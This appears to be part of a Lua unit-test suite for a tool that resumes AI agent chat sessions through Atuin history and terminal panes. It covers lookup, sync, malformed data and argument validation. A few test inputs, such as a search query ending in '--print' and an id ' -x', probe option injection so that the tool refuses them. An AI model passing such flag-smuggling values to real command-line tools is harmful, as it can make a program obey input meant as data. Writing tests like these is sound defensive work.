check("an ID with a filter still finds its chat when chat prints a command",
  csrc == "atuin" and #crow == 1 and crow[1].session_id == B.session_id, #crow)
chat_says = ""
crow, csrc = chats_mod.find(ccfg, "zzz", { links = {} })
check("no output from chat is no matches, not a failure", csrc == "chat" and #crow == 0)
chat_says, chat_argv = nil, nil
crow, csrc = chats_mod.find(ccfg, "lighthouse --print", { links = {} })
check("a searched word that is a chat flag is searched, not obeyed", csrc == "atuin" and chat_argv == nil and #crow == 0, chat_argv)
chat_ok = false
crow, csrc = chats_mod.find(ccfg, "lighthouse", { links = {} })
check("a failing chat helper falls back to Atuin", csrc == "atuin" and #crow == 1)
rex.exec = real_exec

-- A closed link must not hide that the chat runs somewhere else ------------------------------------
local function chat_link(closed_at)
  assert(links.save({ { block_id = "blk-old", chat_id = FRESH.session_id, harness = "claude-code", open = false, closed_at = closed_at, names = {} } }))
end
FRESH.updated_at = iso(0)
chat_link(iso(60 * 24 * 30))
reset()
local again = resume(ctx, { id = FRESH.session_id })
check("a chat active since its pane closed is not resumed into a second copy", #calls.split == 0 and again.message:find("as_is=true", 1, true) ~= nil, again.message)
chat_link(iso(0))
reset()
resume(ctx, { id = FRESH.session_id })
check("a chat whose pane just closed resumes without a question", #calls.split == 1)
FRESH.updated_at = iso(40 * 30)

-- Rex can't read a pane --------------------------------------------------------------------------
os.remove(LINKS)
reset()
resume(ctx, { current = true })
unread_block = "blk-live"
reset()
resume(ctx, { id = LIVE.session_id })
unread_block = nil
check("a pane that can't be read keeps its chat open", open_link("blk-live") and calls.focus[1] == "blk-live" and #calls.split == 0)

-- Links written by another tool --------------------------------------------------------------------
local odd = assert(io.open(store, "w"))
odd:write('{"block_id":"b1","chat_id":"c1","names":"text"}\n{"block_id":1,"chat_id":"c2"}\n{"block_id":"b3","chat_id":"c3","names":["ok",{"x":1}]}\n')
odd:close()
local oddly = links.load(store)
check("malformed links are dropped or cleaned, not a crash in search", #oddly == 2 and #links.match(oddly, { "ok" }) == 1)

-- A search with an agent filter sees past Atuin's best matches of other agents -----------------------
option("search_limit", 3)
reset()
resume(ctx, { query = "fleet agent:pi" })
option("search_limit", nil)
check("an agent filter is applied by Atuin, before its limit", has_item(last_items, PI) ~= nil)

-- One session ID used by two agents -------------------------------------------------------------------
local twin = set(30, { harness = "codex", session_id = "5ade0000-shared-1" })
local twin_old = set(31, { harness = "claude-code", session_id = "5ade0000-shared-1" })
shared_id = twin.session_id
check("a session ID two agents share finds the newest chat", chats_mod.lookup(cfg, shared_id).atuin_id == twin.atuin_id)
check("or the one from the linked agent", chats_mod.lookup(cfg, shared_id, "claude-code").atuin_id == twin_old.atuin_id)
shared_id = nil

-- Atuin errors are not "no chat" ----------------------------------------------------------------------
search_fail = "database disk image is malformed"
local broken = resume(ctx, { id = "ffff9999" })
search_fail = nil
check("a failed ID lookup shows Atuin's error", broken.message:find("malformed", 1, true) ~= nil, broken.message)
local hcfg, down = { atuin_bin = "atuin-x" }, true
rex.exec = function(argv, o)
  if argv[1] == "atuin-x" and down then return { ok = false, timed_out = true, code = -1, stdout = "", stderr = "" } end
  return real_exec(argv, o)
end
local during = chats_mod.local_host(hcfg)
down = false
local later = chats_mod.local_host(hcfg, true)
rex.exec = real_exec
check("a failed host lookup is retried, not remembered as no threads", during == nil and later == HERE, later)

-- A new machine: every chat came from sync, so none can name this machine's host ID.
local new_machine = true
rex.exec = function(argv, o)
  if new_machine and argv[4] == "--this-host" then return { ok = true, code = 0, stdout = "[]\n", stderr = "" } end
  return real_exec(argv, o)
end
cfg._local_host = nil
reset()
local synced = resume(ctx, { id = AWAY.session_id })
check("a machine with no chats of its own still sends another machine's chat there", #calls.split == 0 and synced.host ~= nil, synced.message)
-- Its first own chat arrives right after that read.
new_machine = false
reset()
resume(ctx, { id = OLD.session_id })
check("the first local chat resumes here at once", #calls.split == 1)
rex.exec = real_exec

-- workspace= as people type it ---------------------------------------------------------------------------
for _, typed in ipairs({ "/w/proj/", "../proj", "." }) do
  reset()
  resume(typed == "." and pctx or ctx, { workspace = typed })
  check("workspace=" .. typed .. " finds the folder's chats", has_item(last_items, PROJ2) ~= nil)
end

-- A Rex server started inside an agent hands its chat variable to every pane. It is
-- told apart by the process that started the pane, not by this process's variables.
ps_out = table.concat({
  "  10   1 rex server CLAUDE_CODE_SESSION_ID=leaked-1",
  "  20  10 sleep 600 REX_BLOCK=blk-plain CLAUDE_CODE_SESSION_ID=leaked-1",
  "  30  10 env sleep 600 REX_BLOCK=blk-chat CLAUDE_CODE_SESSION_ID=real-chat-1",
  "  31  30 git status REX_BLOCK=blk-chat CLAUDE_CODE_SESSION_ID=real-chat-1",
}, "\n") .. "\n"
local from_env = require("rex_atuin.links").chats_from_env({ { block_id = "blk-plain" }, { block_id = "blk-chat" } })
check("a chat variable the Rex server carries links no pane; a pane's own still does",
  from_env["blk-plain"] == nil and from_env["blk-chat"] and from_env["blk-chat"].chat_id == "real-chat-1",
  from_env["blk-plain"] and from_env["blk-plain"].chat_id)

-- `rex do recorder.lua` typed (or run by an agent) in a pane carries that pane's own variables.
local real_getenv = os.getenv
local function own_env(in_pane)
  os.getenv = function(k) -- luacheck: ignore 122
    if k == "CLAUDE_CODE_SESSION_ID" then return "real-chat-1" end
    if k == "REX_BLOCK" then return in_pane and "blk-chat" or nil end
    return real_getenv(k)
  end
  local got = require("rex_atuin.links").chats_from_env({ { block_id = "blk-chat" } })
  os.getenv = real_getenv -- luacheck: ignore 122
  return got["blk-chat"]
end
check("a recorder started from an agent's pane still links that pane", own_env(true) ~= nil)
check("a variable the server itself carries is still ignored", own_env(false) == nil)

-- Empty arguments mean "not given", as an unset shell variable leaves them.
reset()
local eok, eres = pcall(resume, ctx, { id = OLD.session_id, harness = "", agent = "", host = "" })
check("an empty harness= resumes in the chat's own agent", eok and #calls.split == 1 and eres.harness == nil, eres)
reset()
resume(ctx, { agent = "", host = "" })
check("empty agent= and host= filter nothing", has_item(last_items, { session_id = "__search__" }) ~= nil)

-- Several chats share the prefix: opening a pane would only show Atuin's refusal.
for _, how in ipairs({ { harness = "codex" }, { fork = true } }) do
  reset()
  how.id = "1000000"
  local many_chats = resume(ctx, how)
  check("an ambiguous ID with " .. (how.fork and "fork" or "harness") .. " asks for more of the ID",
    #calls.split == 0 and tostring(many_chats.message):find("use more of the ID", 1, true) ~= nil, many_chats.message)
end

-- An id with a space before a dash is trimmed, then refused as an option, never looked up.
reset()
local sok, serr = pcall(resume, ctx, { id = " -x", target = "split" })
check("an id padded before a dash is refused like a bare dash", not sok and tostring(serr):find("invalid thread id", 1, true) ~= nil, serr)
local wok, werr = pcall(resume, ctx, { id = "   " })
check("a blank id is refused as empty", not wok and tostring(werr):find("cannot be empty", 1, true) ~= nil, werr)

print(string.format("RESUME_UNIT_OK (%d checks)", passed))
